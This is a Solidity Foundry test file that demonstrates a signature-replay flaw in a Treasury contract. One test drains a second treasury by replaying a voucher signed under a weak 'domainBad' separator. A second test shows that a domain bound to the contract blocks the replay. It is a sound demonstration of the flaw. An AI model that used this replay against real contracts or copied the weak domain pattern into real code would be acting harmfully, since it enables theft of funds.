// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
import "forge-std/console2.sol";
import "../src/Treasury.sol";

contract ReplayTest is Test {
    receive() external payable {} // accept the payout calls

    uint pk; address signer; Treasury a; Treasury b;

    function setUp() public {
        pk = 0xA11CE; signer = vm.addr(pk);
        a = new Treasury(signer); b = new Treasury(signer);
        vm.deal(address(a), 100e18); vm.deal(address(b), 100e18);
    }

    function _sign(bytes32 domain, uint amount, uint nonce, uint deadline)
        internal view returns (uint8 v, bytes32 r, bytes32 s)
    {
        (v, r, s) = vm.sign(pk, a.digest(domain, amount, nonce, deadline));
    }

    function testCrossContractReplay() public {
        uint amount = 100e18; uint nonce = 1; uint deadline = block.timestamp + 1 days;
        (uint8 v, bytes32 r, bytes32 s) = _sign(a.domainBad(), amount, nonce, deadline);

        // Intended: cash the voucher on treasury A.
        a.cashBad(amount, nonce, deadline, v, r, s);

        // Attacker replays the SAME signature on treasury B (same bad domain).
        uint before = address(b).balance;
        b.cashBad(amount, nonce, deadline, v, r, s);
        uint drained = before - address(b).balance;
        console2.log("Replayed on second treasury, drained:", drained / 1e18);
        assertEq(drained, 100e18);
    }

    function testGoodDomainBlocksReplay() public {
        uint amount = 100e18; uint nonce = 1; uint deadline = block.timestamp + 1 days;
        (uint8 v, bytes32 r, bytes32 s) = _sign(a.domainGood(), amount, nonce, deadline);
        a.cashGood(amount, nonce, deadline, v, r, s);
        vm.expectRevert(bytes("sig")); // domain binds to A, so B rejects
        b.cashGood(amount, nonce, deadline, v, r, s);
    }
}
